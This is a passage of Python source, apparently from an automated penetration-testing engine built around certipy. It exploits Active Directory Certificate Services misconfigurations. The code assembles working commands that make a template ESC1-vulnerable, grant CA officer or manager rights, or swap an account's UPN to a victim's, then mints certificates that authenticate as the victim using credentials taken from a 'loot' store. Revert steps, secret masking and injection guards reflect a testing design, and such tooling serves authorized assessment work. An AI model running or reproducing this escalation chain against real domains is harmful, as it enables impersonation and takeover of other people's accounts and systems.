                raise ValueError("esc9/esc10/esc16 need target_account (yours) and victim_upn (to inject)")
            if not self.template:
                raise ValueError("esc9/esc10/esc16 need template (a client-auth template the account can enroll)")
            # the cert's UPN is read from the ENROLLING account, so the login must BE the account whose
            # UPN we swapped -- otherwise the swap buys nothing and the cert maps to the wrong identity.
            if self.username.split("@")[0].lower() != self.target_account.lower():
                raise ValueError("esc9/esc10/esc16: the login (username) must be the target_account you swap")
        return self

    def action_class(self) -> ActionClass:
        return ADWRITE_ACTION_CLASS

    def _hashes(self) -> str:
        return f"{self.lm_hash or _BLANK_LM}:{self.nt_hash}"

    def officer_principal(self) -> str:
        """The sAMAccountName we add/remove as a CA officer (the login itself, for the esc7 flows)."""
        return self.username.split("@")[0]

    def mints(self) -> bool:
        """Whether a cert is produced. True for esc4, esc7-enable, esc7-issue_request and the UPN-swap
        family; False only for the bare esc7 officer/manager GRANT (revertible, but no cert on its
        own -- pair it with issue_request or enable_template to actually mint)."""
        if self.variant is AdWriteVariant.esc7:
            return self.esc7_right in (Esc7Right.enable_template, Esc7Right.issue_request)
        return True

    def is_esc7_issue(self) -> bool:
        return self.variant is AdWriteVariant.esc7 and self.esc7_right is Esc7Right.issue_request

    def to_req_request(self, **secret) -> CertipyReqRequest:
        """The `certipy req` the mint phase runs, as the enrollment login. For the UPN-swap family the
        SAN is NOT spoofed (the cert maps to the victim via the swapped account UPN); for esc4/esc7 we
        spoof upn/sid/application-policies as given."""
        spoof = self.variant in (AdWriteVariant.esc4, AdWriteVariant.esc7)
        return CertipyReqRequest(
            domain=self.domain, username=self.username, dc_ip=self.dc_ip, ca=self.ca,
            template=self.template or "", upn=self.upn if spoof else None,
            sid=self.sid if spoof else None,
            application_policies=list(self.application_policies) if spoof else [],
            authenticate=True, timeout=self.timeout, **secret,
        )


class CertipyAdWriteSpec(BaseModel):
    """The persistable part of an AD-write op: everything but the secret. Names a depot credential;
    the engine reveals it at run time and calls to_request(). dc_ip is the plan's policy target."""

    model_config = ConfigDict(extra="forbid")

    variant: AdWriteVariant
    domain: str
    username: str
    credential_id: str
    dc_ip: str
    ca: str
    template: str | None = None
    upn: str | None = None
    sid: str | None = None
    application_policies: list[str] = Field(default_factory=list)
    esc1_target_sid: str | None = None
    esc7_right: Esc7Right | None = None
    esc7_template: str | None = None
    target_account: str | None = None
    victim_upn: str | None = None
    timeout: int = Field(default=60, ge=1, le=600)

    _domain = field_validator("domain")(CertipyFindRequest._domain.__func__)
    _username = field_validator("username")(CertipyFindRequest._username.__func__)
    _dc_ip = field_validator("dc_ip")(CertipyFindRequest._dc_ip.__func__)
    _ca = field_validator("ca")(CertipyReqRequest._name.__func__)
    _tpl = field_validator("template", "esc7_template")(CertipyAdWriteRequest._tpl.__func__)
    _upn = field_validator("upn", "victim_upn")(CertipyReqRequest._upn.__func__)
    _sid = field_validator("sid")(CertipyReqRequest._sid.__func__)
    _esc1_sid = field_validator("esc1_target_sid")(CertipyAdWriteRequest._esc1_sid.__func__)
    _app = field_validator("application_policies")(CertipyReqRequest._app_policies.__func__)
    _target_account = field_validator("target_account")(CertipyAdWriteRequest._target_account.__func__)

    @field_validator("credential_id")
    @classmethod
    def _credential(cls, value: str) -> str:
        value = value.strip()
        if not _LOOT_ID.match(value):
            raise ValueError("credential_id must be a depot loot id")
        return value

    def action_class(self) -> ActionClass:
        return ADWRITE_ACTION_CLASS

    def to_request(self, **secret) -> CertipyAdWriteRequest:
        return CertipyAdWriteRequest(
            variant=self.variant, domain=self.domain, username=self.username, dc_ip=self.dc_ip,
            ca=self.ca, template=self.template, upn=self.upn, sid=self.sid,
            application_policies=list(self.application_policies), esc1_target_sid=self.esc1_target_sid,
            esc7_right=self.esc7_right, esc7_template=self.esc7_template,
            target_account=self.target_account, victim_upn=self.victim_upn, timeout=self.timeout,
            **secret,
        )


def _adwrite_auth_argv(req: CertipyAdWriteRequest, *, mask: bool) -> list[str]:
    """The shared -u/-dc-ip/<secret> tail every template|ca|account verb takes."""
    stars = "********"
    argv = ["-u", req.username if "@" in req.username else f"{req.username}@{req.domain}",
            "-dc-ip", req.dc_ip, "-timeout", str(req.timeout)]
    if req.password is not None:
        argv += ["-p", stars if mask else req.password]
    elif req.nt_hash is not None:
        argv += ["-hashes", stars if mask else req._hashes()]
    elif req.aes_key is not None:
        argv += ["-aes", stars if mask else req.aes_key]
    else:
        argv += ["-k", "-no-pass"]
    return argv


def _adwrite_guard(argv: list[str], req: CertipyAdWriteRequest, extra_exempt: set[str]) -> list[str]:
    """Injection guard: structural args must be SAFE; the secret + free-form names are exempt."""
    stars = "********"
    # the computed -u login (user@domain, or a machine account like attacker$@domain): validated by
    # _USERNAME and passed to shell-free exec as one argv element, so it is exempt from the structural
    # guard (which would reject the legitimate '$' in a machine-account name).
    login = req.username if "@" in req.username else f"{req.username}@{req.domain}"
    exempt = {req.password, req.aes_key, req._hashes() if req.nt_hash else None, stars,
              req.ca, req.template, req.esc7_template, req.target_account, req.victim_upn,
              login, req.username, *req.application_policies} | extra_exempt
    for arg in argv:
        if arg in exempt:
            continue
        if not _SAFE_ARG.match(arg):
            raise ValueError(f"refusing unsafe argument: {arg!r}")
    return argv


def build_adwrite_read_argv(req: CertipyAdWriteRequest, *, mask: bool = False) -> list[str]:
    """`certipy account read -user <target_account>` -- the UPN-swap pre-read that captures the
    original UPN so the teardown can restore it. Only for the esc9/esc10/esc16 family."""
    if req.variant not in _UPN_SWAP_VARIANTS:
        raise ValueError("read is only for the esc9/esc10/esc16 UPN swap")
    argv = ["certipy", "account", "read", "-user", req.target_account or ""]
    argv += _adwrite_auth_argv(req, mask=mask)
    return _adwrite_guard(argv, req, {req.target_account or ""})


def build_ca_issue_request_argv(req: CertipyAdWriteRequest, *, request_id: int, mask: bool = False) -> list[str]:
    """`certipy ca -ca <ca> -issue-request <id>` -- the ESC7 issue step: an officer approves the
    pending request so it can be retrieved. Success line: 'Successfully issued certificate request ID N'."""
    argv = ["certipy", "ca", "-ca", req.ca, "-issue-request", str(request_id)]
    argv += _adwrite_auth_argv(req, mask=mask)
    return _adwrite_guard(argv, req, set())


def build_adwrite_setup_argv(req: CertipyAdWriteRequest, *, mask: bool = False,
                             backup_base: str = ADWRITE_BACKUP_STEM) -> list[str]:
    """The WRITE: make the template ESC1-vulnerable (esc4), enable/grant on the CA (esc7), or swap the
    account UPN to the victim (esc9/esc10). backup_base is the runner-chosen stem for esc4's config
    backup (certipy appends .json). -force is always set: the runner has no tty for the y/N prompt."""
    v = req.variant
    if v is AdWriteVariant.esc4:
        argv = ["certipy", "template", "-template", req.template or "",
                "-save-configuration", backup_base, "-write-default-configuration"]
        if req.esc1_target_sid:
            argv += [req.esc1_target_sid]
        argv += ["-force"]
    elif v is AdWriteVariant.esc7:
        argv = ["certipy", "ca", "-ca", req.ca]
        if req.esc7_right is Esc7Right.enable_template:
            argv += ["-enable-template", req.esc7_template or ""]
        elif req.esc7_right is Esc7Right.add_manager:
            argv += ["-add-manager", req.officer_principal()]
        else:  # add_officer OR issue_request -- both open with granting ManageCertificates (officer)
            argv += ["-add-officer", req.officer_principal()]
    else:  # esc9 / esc10 / esc16 -- swap the controlled account's UPN to the victim
        argv = ["certipy", "account", "update", "-user", req.target_account or "",
                "-upn", req.victim_upn or ""]
    argv += _adwrite_auth_argv(req, mask=mask)
    return _adwrite_guard(argv, req, {backup_base, req.esc1_target_sid or "",
                                      req.officer_principal()})


def build_adwrite_teardown_argv(req: CertipyAdWriteRequest, *, mask: bool = False,
                                backup_base: str = ADWRITE_BACKUP_STEM,
                                original_upn: str | None = None) -> list[str]:
    """The INVERSE of the write: restore the template from backup (esc4), disable/ungrant on the CA
    (esc7), or restore the account's original UPN -- deleting it if it had none (esc9/esc10). This is
    the revert the runner RUNS in the same job; its success sets ChangeRecord.reverted."""
    v = req.variant
    if v is AdWriteVariant.esc4:
        argv = ["certipy", "template", "-template", req.template or "",
                "-write-configuration", f"{backup_base}.json", "-no-save", "-force"]
    elif v is AdWriteVariant.esc7:
        argv = ["certipy", "ca", "-ca", req.ca]
        if req.esc7_right is Esc7Right.enable_template:
            argv += ["-disable-template", req.esc7_template or ""]
        elif req.esc7_right is Esc7Right.add_manager:
            argv += ["-remove-manager", req.officer_principal()]
        else:  # add_officer OR issue_request -- undo the officer grant
            argv += ["-remove-officer", req.officer_principal()]
    else:  # esc9 / esc10 / esc16 -- restore original UPN, or delete it (empty -upn) if there was none
        argv = ["certipy", "account", "update", "-user", req.target_account or "",
                "-upn", original_upn or ""]
    argv += _adwrite_auth_argv(req, mask=mask)
    return _adwrite_guard(argv, req, {f"{backup_base}.json", original_upn or "",
                                      req.officer_principal()})


def render_adwrite_command(req: CertipyAdWriteRequest) -> str:
    """The setup command line for the operator (plan.command), with the enrollment secret masked."""
    return " ".join(build_adwrite_setup_argv(req, mask=True))


def manual_revert_command(req: CertipyAdWriteRequest, *, original_upn: str | None = None) -> str:
    """The exact teardown command, masked -- surfaced to the operator when the auto-revert FAILS so
    the directory is never left misconfigured with no way back. backup_base is left as the stem since
    the runner's ephemeral backup is gone by then; esc4 revert needs re-saving (noted in the WARNING)."""
    return " ".join(build_adwrite_teardown_argv(req, mask=True, original_upn=original_upn))


_TEMPLATE_UPDATED = re.compile(r"Successfully updated '(?P<name>[^']+)'")  # template apply/restore AND account update
_TEMPLATE_BACKUP = re.compile(r"Wrote current configuration for '[^']+' to '(?P<path>[^']+)'")
_TEMPLATE_NOCHANGE = re.compile(r"New configuration is the same as old configuration")
_CA_RIGHT = re.compile(r"Successfully (?P<verb>added|removed) (?P<right>officer|manager) '(?P<who>[^']+)' on '(?P<ca>[^']+)'")
_CA_TEMPLATE_TOGGLE = re.compile(r"Successfully (?P<verb>enabled|disabled) '(?P<tpl>[^']+)' on '(?P<ca>[^']+)'")
_CA_ISSUED = re.compile(r"Successfully issued certificate request ID (?P<id>\d+)")
_ACCOUNT_UPN = re.compile(r"^\s*userPrincipalName\s+:\s*(?P<upn>\S.*?)\s*$", re.M)


def parse_ca_issue(stdout: str) -> dict:
    """Did `certipy ca -issue-request` approve the pending request? (ESC7 issue flow.)"""
    return {"ok": bool(_CA_ISSUED.search(stdout))}


def parse_adwrite_read(stdout: str) -> dict:
    """Pull the account's CURRENT userPrincipalName out of `certipy account read`. None means the
    account has no UPN set (so the teardown DELETEs the injected one rather than restoring a value)."""
    m = _ACCOUNT_UPN.search(stdout)
    return {"original_upn": m.group("upn") if m else None}


def parse_adwrite_phase(stdout: str, *, variant: AdWriteVariant, phase: str) -> dict:
    """Did a write/restore phase succeed? phase is 'setup' or 'teardown'. Returns ok + any backup
    path (esc4 setup) + a short detail string. Matches the verified certipy 5.1.0 success lines."""
    out: dict = {"ok": False, "backup_path": None, "detail": ""}
    if variant is AdWriteVariant.esc4:
        m = _TEMPLATE_BACKUP.search(stdout)
        if m:
            out["backup_path"] = m.group("path")
        # a restore that is a no-op (config already matches) is still a success for our purposes
        out["ok"] = bool(_TEMPLATE_UPDATED.search(stdout)) or bool(_TEMPLATE_NOCHANGE.search(stdout))
        out["detail"] = "template configuration written"
    elif variant is AdWriteVariant.esc7:
        mt = _CA_TEMPLATE_TOGGLE.search(stdout)
        mr = _CA_RIGHT.search(stdout)
        if mt:
            out["ok"] = True
            out["detail"] = f"{mt.group('verb')} template {mt.group('tpl')!r} on {mt.group('ca')!r}"
        elif mr:
            out["ok"] = True
            out["detail"] = f"{mr.group('verb')} {mr.group('right')} {mr.group('who')!r} on {mr.group('ca')!r}"
    else:  # esc9 / esc10
        out["ok"] = bool(_TEMPLATE_UPDATED.search(stdout))
        out["detail"] = "account userPrincipalName updated"
    return out


class Finding(BaseModel):
    kind: str  # "template" or "ca"
    name: str
    escs: list[str]  # e.g. ["ESC1", "ESC8"], sorted, unique


def parse_findings(text: str) -> list[Finding]:
    """Pull vulnerable templates and CAs out of `certipy find -stdout -vulnerable` text.

    Walks the "Certificate Templates" and "Certificate Authorities" sections. For each named
    item that carries a "[!] Vulnerabilities" block, the ESC ids in that block become the
    finding. Names are filtered through a strict pattern, so a crafted template name cannot
    smuggle a shell argument or an instruction downstream. Validate against a live run.
    """
    findings: list[Finding] = []
    section = ""  # "template" | "ca" | ""
    cur_name: str | None = None
    cur_escs: set[str] = set()
    in_vulns = False

    def flush() -> None:
        nonlocal cur_name, cur_escs, in_vulns
        if cur_name and cur_escs and len(findings) < MAX_FINDINGS:
            findings.append(Finding(kind=section or "template", name=cur_name,
                                    escs=sorted(cur_escs, key=lambda e: int(e[3:]))))
        cur_name, cur_escs, in_vulns = None, set(), False

    for raw in text.splitlines():
        line = raw.strip()
        if _SECTION_TEMPLATES.match(line):
            flush(); section = "template"; continue
        if _SECTION_CAS.match(line):
            flush(); section = "ca"; continue

        name_match = _TEMPLATE_NAME.match(line) or _CA_NAME.match(line)
        if name_match:
            flush()
            candidate = name_match.group(1).strip()
            cur_name = candidate if _NAME.match(candidate) else None
            continue

        if _VULN_HEADER.search(line):
            in_vulns = True
            continue

        if in_vulns and cur_name:
            for esc in _ESC.findall(line):
                num = int(esc)
                if 1 <= num <= 17:  # certipy 5.1.0 find detects through ESC17 (ESC15/16/17 added recently)
                    cur_escs.add(f"ESC{num}")
    flush()

    # dedupe by (kind, name), union the ESCs
    merged: dict[tuple[str, str], set[str]] = {}
    for f in findings:
        merged.setdefault((f.kind, f.name), set()).update(f.escs)
    return [
        Finding(kind=k, name=n, escs=sorted(escs, key=lambda e: int(e[3:])))
        for (k, n), escs in merged.items()
    ][:MAX_FINDINGS]
